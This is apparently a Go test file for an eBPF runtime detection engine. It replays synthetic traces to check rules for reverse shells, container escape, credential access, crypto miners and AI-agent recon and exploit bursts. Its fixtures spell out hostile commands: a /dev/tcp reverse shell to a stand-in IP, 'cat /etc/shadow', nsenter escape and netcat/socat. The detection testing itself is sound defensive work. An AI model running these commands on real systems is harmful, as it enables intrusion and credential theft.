	match, _ := ebpf.RuleMetadata(ebpf.RuleAgenticAttackChain)
	base.RuleID = match.RuleID
	base.RuleTitle = match.Title
	base.MITRETechnique = match.MITRETechnique
	base.Severity = match.Severity
	h.lastChainAlert = ts
	return &ebpf.BehavioralAlert{
		Match: match,
		Event: base,
		Evidence: map[string]any{
			"stages":         holdoutV021SortedStages(h.stages),
			"stage_count":    len(h.stages),
			"window_seconds": 300,
		},
	}
}

func holdoutV021ResolveEventTime(evt models.RuntimeEvent, now time.Time) time.Time {
	if now.IsZero() {
		now = holdoutFallbackTime
	}
	if !evt.Timestamp.IsZero() &&
		!evt.Timestamp.Before(now.Add(-holdoutV021KillChainWindow)) &&
		!evt.Timestamp.After(now.Add(time.Minute)) {
		return evt.Timestamp
	}
	return now
}

func (e *holdoutV021Engine) observeRuntime(hostID string, evt models.RuntimeEvent, allowlist, canaryPaths []string, now time.Time) []ebpf.BehavioralAlert {
	if now.IsZero() {
		now = holdoutFallbackTime
	}
	ts := holdoutV021ResolveEventTime(evt, now)
	unscopedAllowlisted := len(allowlist) > 0 && ebpf.MatchesAllowlist(&evt, allowlist)
	h := e.host(hostID, ts)
	h.prune(h.lastSeen)

	var alerts []ebpf.BehavioralAlert
	var stages []string
	canaryPath := ""
	canaryMatched := false
	if evt.RuleID == ebpf.RuleCanaryAccess {
		canaryPath = evt.FilePath
		canaryMatched = true
	} else if match, matched, ok := ebpf.EvaluateCanaryAccess(&evt, canaryPaths); ok {
		canaryPath = matched
		canaryMatched = true
		alerts = append(alerts, ebpf.BehavioralAlert{
			Match: match,
			Event: evt,
			Evidence: map[string]any{
				"canary_path": canaryPath,
				"file_path":   evt.FilePath,
				"comm":        evt.Comm,
				"exe":         evt.Exe,
				"pid":         evt.PID,
				"uid":         evt.UID,
			},
		})
	}
	if canaryMatched {
		stages = append(stages, ebpf.StageCanaryAccess)
	}

	if !unscopedAllowlisted {
		if probe := holdoutV021ReconProbe(&evt); probe != "" &&
			!(len(allowlist) > 0 && ebpf.MatchesAllowlistForRule(&evt, ebpf.RuleAgenticReconBurst, allowlist)) {
			h.addEvent(holdoutV021WindowEvent{at: ts, uid: evt.UID, kind: "recon", label: probe})
			names, count := h.reconStats(ts, evt.UID)
			if names != nil {
				match, _ := ebpf.RuleMetadata(ebpf.RuleAgenticReconBurst)
				alerts = append(alerts, ebpf.BehavioralAlert{
					Match: match,
					Event: holdoutV021Synthetic(evt, match, ts),
					Evidence: map[string]any{
						"uid":             evt.UID,
						"distinct_probes": names,
						"probe_count":     count,
						"window_seconds":  30,
					},
				})
				h.lastReconAlert[evt.UID] = ts
				holdoutV021CapAlertTimes(h.lastReconAlert)
				stages = append(stages, ebpf.StageReconBurst)
			}
		}
		if tool := holdoutV021ExploitToolName(&evt); tool != "" &&
			!(len(allowlist) > 0 && ebpf.MatchesAllowlistForRule(&evt, ebpf.RuleAgenticExploitLoop, allowlist)) {
			h.addEvent(holdoutV021WindowEvent{
				at:     ts,
				uid:    evt.UID,
				kind:   "exploit",
				label:  tool,
				target: holdoutV021BenignLocalScriptTarget(&evt, tool),
			})
			count, tools := h.exploitStats(ts, evt.UID)
			if tools != nil {
				match, _ := ebpf.RuleMetadata(ebpf.RuleAgenticExploitLoop)
				alerts = append(alerts, ebpf.BehavioralAlert{
					Match: match,
					Event: holdoutV021Synthetic(evt, match, ts),
					Evidence: map[string]any{
						"uid":            evt.UID,
						"event_count":    count,
						"tools":          tools,
						"window_seconds": 30,
					},
				})
				h.lastExploit[evt.UID] = ts
				holdoutV021CapAlertTimes(h.lastExploit)
				stages = append(stages, ebpf.StageExploitLoop)
			}
		}
		if stage, ok := holdoutV021StageForRule(evt.RuleID); ok && stage != ebpf.StageCanaryAccess {
			stages = append(stages, stage)
		}
		if evt.RuleID == "" {
			v := holdoutV021NewView(&evt)
			if v.isOffensiveTooling() &&
				!(len(allowlist) > 0 && ebpf.MatchesAllowlistForRule(&evt, ebpf.RuleOffensiveTooling, allowlist)) {
				stages = append(stages, ebpf.StageOffensiveTool)
			}
		}
	}

	chainMatch, _ := ebpf.RuleMetadata(ebpf.RuleAgenticAttackChain)
	if alert := holdoutV021RecordStages(h, stages, ts, holdoutV021Synthetic(evt, chainMatch, ts)); alert != nil {
		alerts = append(alerts, *alert)
	}
	return alerts
}

func (e *holdoutV021Engine) observeAuth(hostID, srcIP string, failed int, ts time.Time) []ebpf.BehavioralAlert {
	if hostID == "" || failed <= 0 {
		return nil
	}
	if ts.IsZero() {
		ts = holdoutFallbackTime
	}
	h := e.host(hostID, ts)
	h.prune(h.lastSeen)
	base := models.RuntimeEvent{HostID: hostID, Timestamp: ts, Kind: ebpf.StageAuthBurst}
	if alert := holdoutV021RecordStages(h, []string{ebpf.StageAuthBurst}, ts, base); alert != nil {
		return []ebpf.BehavioralAlert{*alert}
	}
	return nil
}

func runV021HoldoutTrace(input HoldoutTraceInput) HoldoutObserved {
	hostID := strings.TrimSpace(input.HostID)
	if hostID == "" {
		hostID = holdoutDefaultHostID
	}
	engine := &holdoutV021Engine{hosts: make(map[string]*holdoutV021Host)}
	var obs HoldoutObserved
	seq := 0
	for _, item := range orderedHoldoutInputs(input) {
		if item.isAuth {
			at := item.at
			if at.IsZero() {
				at = holdoutFallbackTime
			}
			alerts := engine.observeAuth(hostID, item.auth.SrcIP, item.auth.FailedCount, at)
			collectHoldoutAlerts(&obs, alerts, hostID, at)
			continue
		}
		evt := item.event.Event
		evt.RuleID = ""
		evt.RuleTitle = ""
		evt.MITRETechnique = ""
		evt.Severity = models.SeverityInfo
		arrival := item.at
		if arrival.IsZero() {
			arrival = holdoutFallbackTime
		}
		if evt.Timestamp.IsZero() {
			evt.Timestamp = arrival
		}
		origTS := evt.Timestamp
		minTS := arrival.Add(-7 * 24 * time.Hour)
		maxTS := arrival.Add(5 * time.Minute)
		if evt.Timestamp.Before(minTS) {
			evt.Timestamp = minTS
		} else if evt.Timestamp.After(maxTS) {
			evt.Timestamp = maxTS
		}
		evt.WorkspaceID = holdoutWorkspaceID
		evt.HostID = hostID
		if evt.Kind == "" {
			evt.Kind = models.RuntimeKindExec
		}
		switch evt.Kind {
		case models.RuntimeKindExec, models.RuntimeKindNetConnect, models.RuntimeKindFileOpen, models.RuntimeKindPrivEsc, models.RuntimeKindNetBind:
		default:
			evt.Kind = models.RuntimeKindExec
		}
		if evt.SensorMode == "" {
			evt.SensorMode = models.RuntimeModeCoreEBPF
		}
		if evt.ID == "" {
			seq++
			evt.ID = fmt.Sprintf("rte_v021_%d", seq)
		} else {
			evt.ID = ebpf.SanitizeRuntimeEventID(evt.ID)
		}

		canaryMatch, _, isCanary := ebpf.EvaluateCanaryAccess(&evt, input.CanaryPaths)
		var match ebpf.DetectionMatch
		var matched bool
		if isCanary {
			match, matched = canaryMatch, true
		} else {
			match, matched = holdoutV021Evaluate(&evt, input.Allowlist)
		}
		if matched {
			evt.RuleID = match.RuleID
			evt.RuleTitle = match.Title
			evt.MITRETechnique = match.MITRETechnique
			evt.Severity = match.Severity
		} else {
			evt.RuleID = ""
			evt.RuleTitle = ""
			evt.MITRETechnique = ""
			evt.Severity = models.SeverityInfo
		}
		behavioralEvt := evt
		behavioralEvt.Timestamp = origTS
		alerts := engine.observeRuntime(hostID, behavioralEvt, input.Allowlist, input.CanaryPaths, arrival)
		ebpf.RedactRuntimeEvent(&evt)
		if matched && models.SeverityRank(match.Severity) >= models.SeverityRank(models.SeverityHigh) {
			obs.PrimaryAlerts = append(obs.PrimaryAlerts, evt)
		}
		collectHoldoutAlerts(&obs, alerts, hostID, arrival)
	}
	return obs
}

func TestHoldoutV021BaselineParityAllOriginalPrimaryRules(t *testing.T) {
	base := time.Date(2026, 4, 9, 0, 0, 0, 0, time.UTC)
	cases := []struct {
		name string
		rule string
		evt  models.RuntimeEvent
	}{
		{
			name: "reverse shell",
			rule: ebpf.RuleReverseShell,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "sh", Exe: "/bin/sh", Args: "sh -c 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1'", UID: 1000},
		},
		{
			name: "container escape",
			rule: ebpf.RuleContainerEscape,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "nsenter", Exe: "/usr/bin/nsenter", Args: "nsenter -t 1 --mount --pid -- true", ContainerID: "ctr-abc", UID: 0},
		},
		{
			name: "memfd exec",
			rule: ebpf.RuleMemfdExec,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "helper", Exe: "/memfd:payload", UID: 1000},
		},
		{
			name: "offensive tooling",
			rule: ebpf.RuleOffensiveTooling,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "nmap", Exe: "/usr/bin/nmap", Args: "nmap -sV 198.51.100.5", UID: 1000},
		},
		{
			name: "crypto miner markers",
			rule: ebpf.RuleCryptoMiner,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "xmrig", Exe: "/usr/bin/xmrig", Args: "xmrig --donate-level 1", UID: 1000},
		},
		{
			name: "credential access",
			rule: ebpf.RuleCredentialAccess,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "cat", Exe: "/usr/bin/cat", FilePath: "/etc/shadow", Args: "cat /etc/shadow", UID: 1000},
		},
		{
			name: "unexpected privesc",
			rule: ebpf.RuleUnexpectedPrivEsc,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindPrivEsc, Comm: "helper", Exe: "/tmp/helper", UID: 0},
		},
		{
			name: "suspicious outbound daemon",
			rule: ebpf.RuleSuspiciousOutbound,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "nginx", Exe: "/usr/sbin/nginx", DestIP: "198.51.100.20", DestPort: 443, UID: 33},
		},
		{
			name: "suspicious dns tunnel",
			rule: ebpf.RuleSuspiciousDNS,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "iodine", Exe: "/usr/bin/iodine", Args: "iodine tunnel.example", UID: 1000},
		},
		{
			name: "unexpected bind",
			rule: ebpf.RuleUnexpectedBind,
			evt:  models.RuntimeEvent{Kind: models.RuntimeKindNetBind, Comm: "nc", Exe: "/usr/bin/nc", DestPort: 4444, UID: 1000},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			ev := tc.evt
			ev.ID = "v021-" + tc.name
			ev.Timestamp = base
			input := HoldoutTraceInput{
				ID:     "v021-trace-" + tc.name,
				HostID: "host-v021-" + tc.name,
				Events: []HoldoutEvent{{ArrivalTime: base, Event: ev}},
			}
			obs := runV021HoldoutTrace(input)
			found := false
			for _, alert := range obs.PrimaryAlerts {
				if alert.RuleID == tc.rule {
					found = true
					if alert.RuleTitle == "" || alert.MITRETechnique == "" || alert.Severity == "" {
						t.Fatalf("primary alert missing metadata: %+v", alert)
					}
				}
			}
			if !found {
				t.Fatalf("v0.21 runner did not fire %s: primary=%+v burst=%+v", tc.rule, obs.PrimaryAlerts, obs.BurstAlerts)
			}
		})
	}
}

func TestHoldoutV021BaselineParityBurstDetectors(t *testing.T) {
	base := time.Date(2026, 4, 9, 1, 0, 0, 0, time.UTC)

	t.Run("recon burst", func(t *testing.T) {
		probes := []string{"whoami", "id", "uname", "ip", "ifconfig", "ss"}
		var events []HoldoutEvent
		for i, probe := range probes {
			at := base.Add(time.Duration(i) * time.Second)
			events = append(events, HoldoutEvent{
				ArrivalTime: at,
				Event: models.RuntimeEvent{
					ID:        fmt.Sprintf("v021-recon-%d", i),
					Timestamp: at,
					Kind:      models.RuntimeKindExec,
					Comm:      probe,
					Exe:       "/usr/bin/" + probe,
					UID:       1000,
				},
			})
		}
		obs := runV021HoldoutTrace(HoldoutTraceInput{ID: "v021-recon", HostID: "host-v021-recon", Events: events})
		if !holdoutHasBurstRule(obs.BurstAlerts, ebpf.RuleAgenticReconBurst) {
			t.Fatalf("v0.21 recon burst did not fire: %+v", obs.BurstAlerts)
		}
	})

	t.Run("exploit loop", func(t *testing.T) {
		commands := []struct {
			comm, exe, args string
		}{
			{"curl", "/usr/bin/curl", "curl https://a.example/x"},
			{"wget", "/usr/bin/wget", "wget https://b.example/y"},
			{"python3", "/usr/bin/python3", "python3 -c print(1)"},
			{"perl", "/usr/bin/perl", "perl -e print(1)"},
			{"php", "/usr/bin/php", "php -r echo 1"},
			{"nc", "/usr/bin/nc", "nc host 4444"},
			{"bash", "/bin/bash", "bash -c echo"},
			{"socat", "/usr/bin/socat", "socat TCP:host:80 -"},
		}
		var events []HoldoutEvent
		for i, cmd := range commands {
			at := base.Add(time.Duration(i) * time.Second)
			events = append(events, HoldoutEvent{
				ArrivalTime: at,
				Event: models.RuntimeEvent{
					ID:        fmt.Sprintf("v021-exploit-%d", i),
					Timestamp: at,
					Kind:      models.RuntimeKindExec,
					Comm:      cmd.comm,
					Exe:       cmd.exe,
					Args:      cmd.args,
					UID:       1000,
				},
			})
		}
		obs := runV021HoldoutTrace(HoldoutTraceInput{ID: "v021-exploit", HostID: "host-v021-exploit", Events: events})
		if !holdoutHasBurstRule(obs.BurstAlerts, ebpf.RuleAgenticExploitLoop) {
			t.Fatalf("v0.21 exploit loop did not fire: %+v", obs.BurstAlerts)
		}
	})

	t.Run("exploit loop benign guards", func(t *testing.T) {
		var events []HoldoutEvent
		for i := 0; i < 10; i++ {
			at := base.Add(time.Duration(i) * time.Second)
			events = append(events, HoldoutEvent{
				ArrivalTime: at,
				Event: models.RuntimeEvent{
					ID:        fmt.Sprintf("v021-benign-curls-%d", i),
					Timestamp: at,
					Kind:      models.RuntimeKindExec,
					Comm:      "curl",
					Exe:       "/usr/bin/curl",
					Args:      "curl --head https://status.example/health",
					UID:       1000,
				},
			})
			events = append(events, HoldoutEvent{
				ArrivalTime: at.Add(time.Millisecond),
				Event: models.RuntimeEvent{
					ID:        fmt.Sprintf("v021-benign-py-%d", i),
					Timestamp: at.Add(time.Millisecond),
					Kind:      models.RuntimeKindExec,
					Comm:      "python3",
					Exe:       "/usr/bin/python3",
					Args:      "python3 --version",
					UID:       1000,
				},
			})
			events = append(events, HoldoutEvent{
				ArrivalTime: at.Add(2 * time.Millisecond),
				Event: models.RuntimeEvent{
					ID:        fmt.Sprintf("v021-benign-script-%d", i),
					Timestamp: at.Add(2 * time.Millisecond),
					Kind:      models.RuntimeKindExec,
					Comm:      "python3",
					Exe:       "/usr/bin/python3",
					Args:      "python3 /opt/app/job.py",
					UID:       1000,
				},
			})
		}
		obs := runV021HoldoutTrace(HoldoutTraceInput{ID: "v021-burst-guards", HostID: "host-v021-burst-guards", Events: events})
		if holdoutHasBurstRule(obs.BurstAlerts, ebpf.RuleAgenticExploitLoop) {
			t.Fatalf("v0.21 exploit loop fired on benign guards: %+v", obs.BurstAlerts)
		}
	})
}

func holdoutHasBurstRule(alerts []ebpf.BehavioralAlert, ruleID string) bool {
	for _, alert := range alerts {
		if alert.Match.RuleID == ruleID {
			return true
		}
	}
	return false
}

func TestHoldoutCompareRejectsPrecisionPerturbationAndInconsistentResults(t *testing.T) {
	base := HoldoutEvalReport{
		CorpusVersion:      HoldoutCorpusVersion,
		CorpusDigest:       "digest-1",
		TotalTraces:        3,
		IncidentTraces:     2,
		IncidentPassed:     1,
		CleanTraces:        1,
		CleanPassed:        1,
		Recall:             0.5,
		FalsePositiveRate:  0,
		FalsePositiveCount: 0,
		Results: []HoldoutTraceResult{
			{ID: "inc-1", Category: "incident", Passed: true},
			{ID: "inc-2", Category: "incident", Passed: false, MissingRules: []string{ebpf.RuleMemfdExec}},
			{ID: "clean-1", Category: "clean", Passed: true},
		},
	}
	improved := HoldoutEvalReport{
		CorpusVersion:      HoldoutCorpusVersion,
		CorpusDigest:       "digest-1",
		TotalTraces:        3,
		IncidentTraces:     2,
		IncidentPassed:     2,
		CleanTraces:        1,
		CleanPassed:        1,
		Recall:             1.0,
		FalsePositiveRate:  0,
		FalsePositiveCount: 0,
		Results: []HoldoutTraceResult{
			{ID: "inc-1", Category: "incident", Passed: true},
			{ID: "inc-2", Category: "incident", Passed: true},
			{ID: "clean-1", Category: "clean", Passed: true},
		},
	}

	perturbed := improved
	perturbed.Recall = 1.0 - 1e-16
	if ok, reason := CompareHoldoutReports(base, perturbed); ok || !strings.Contains(reason, "recall does not match results") {
		t.Fatalf("expected recall mismatch rejection, got ok=%v reason=%q", ok, reason)
	}

	badMissing := improved
	badMissing.Results = append([]HoldoutTraceResult(nil), improved.Results...)
	badMissing.Results[1] = HoldoutTraceResult{ID: "inc-2", Category: "incident", Passed: true, MissingRules: []string{ebpf.RuleMemfdExec}}
	if ok, reason := CompareHoldoutReports(base, badMissing); ok || !strings.Contains(reason, "missing expectations") {
		t.Fatalf("expected missing expectations rejection, got ok=%v reason=%q", ok, reason)
	}

	badStages := improved
	badStages.Results = append([]HoldoutTraceResult(nil), improved.Results...)
	badStages.Results[0].MaxChainStages = -1
	if ok, reason := CompareHoldoutReports(base, badStages); ok || !strings.Contains(reason, "negative max chain stages") {
		t.Fatalf("expected negative max chain stages rejection, got ok=%v reason=%q", ok, reason)
	}

	badCleanFailed := improved
	badCleanFailed.CleanPassed = 0
	badCleanFailed.FalsePositiveRate = 1.0
	badCleanFailed.Results = append([]HoldoutTraceResult(nil), improved.Results...)
	badCleanFailed.Results[2] = HoldoutTraceResult{ID: "clean-1", Category: "clean", Passed: false, FalsePositiveCount: 0}
	if ok, reason := CompareHoldoutReports(base, badCleanFailed); ok || !strings.Contains(reason, "clean result passed flag inconsistent") {
		t.Fatalf("expected inconsistent clean fail rejection, got ok=%v reason=%q", ok, reason)
	}

	badCleanFired := improved
	badCleanFired.Results = append([]HoldoutTraceResult(nil), improved.Results...)
	badCleanFired.Results[2] = HoldoutTraceResult{ID: "clean-1", Category: "clean", Passed: true, FiredRules: []string{ebpf.RuleMemfdExec}, FalsePositiveCount: 0}
	if ok, reason := CompareHoldoutReports(base, badCleanFired); ok || !strings.Contains(reason, "clean result passed flag inconsistent") {
		t.Fatalf("expected clean passed with FiredRules rejection, got ok=%v reason=%q", ok, reason)
	}
}

func TestHoldoutReplayGeneratedIDDoesNotCollideWithSuppliedID(t *testing.T) {
	base := time.Date(2026, 4, 9, 0, 0, 0, 0, time.UTC)
	input := HoldoutTraceInput{
		ID:     "id-collision",
		HostID: "host-id-collision",
		Events: []HoldoutEvent{
			{
				ArrivalTime: base,
				Event: models.RuntimeEvent{
					ID:        "",
					Timestamp: base,
					Kind:      models.RuntimeKindExec,
					Comm:      "helper",
					Exe:       "/memfd:first",
				},
			},
			{
				ArrivalTime: base.Add(time.Second),
				Event: models.RuntimeEvent{
					ID:        "rte_holdout_1",
					Timestamp: base.Add(time.Second),
					Kind:      models.RuntimeKindExec,
					Comm:      "helper",
					Exe:       "/memfd:second",
				},
			},
			{
				ArrivalTime: base.Add(2 * time.Second),
				Event: models.RuntimeEvent{
					ID:        " rte_holdout_1 ",
					Timestamp: base.Add(2 * time.Second),
					Kind:      models.RuntimeKindExec,
					Comm:      "helper",
					Exe:       "/memfd:third",
				},
			},
		},
	}
	obs := RunCurrentHoldoutTrace(input)
	if len(obs.PrimaryAlerts) != 3 {
		t.Fatalf("primary alerts = %d, want 3 distinct non-colliding IDs", len(obs.PrimaryAlerts))
	}
}
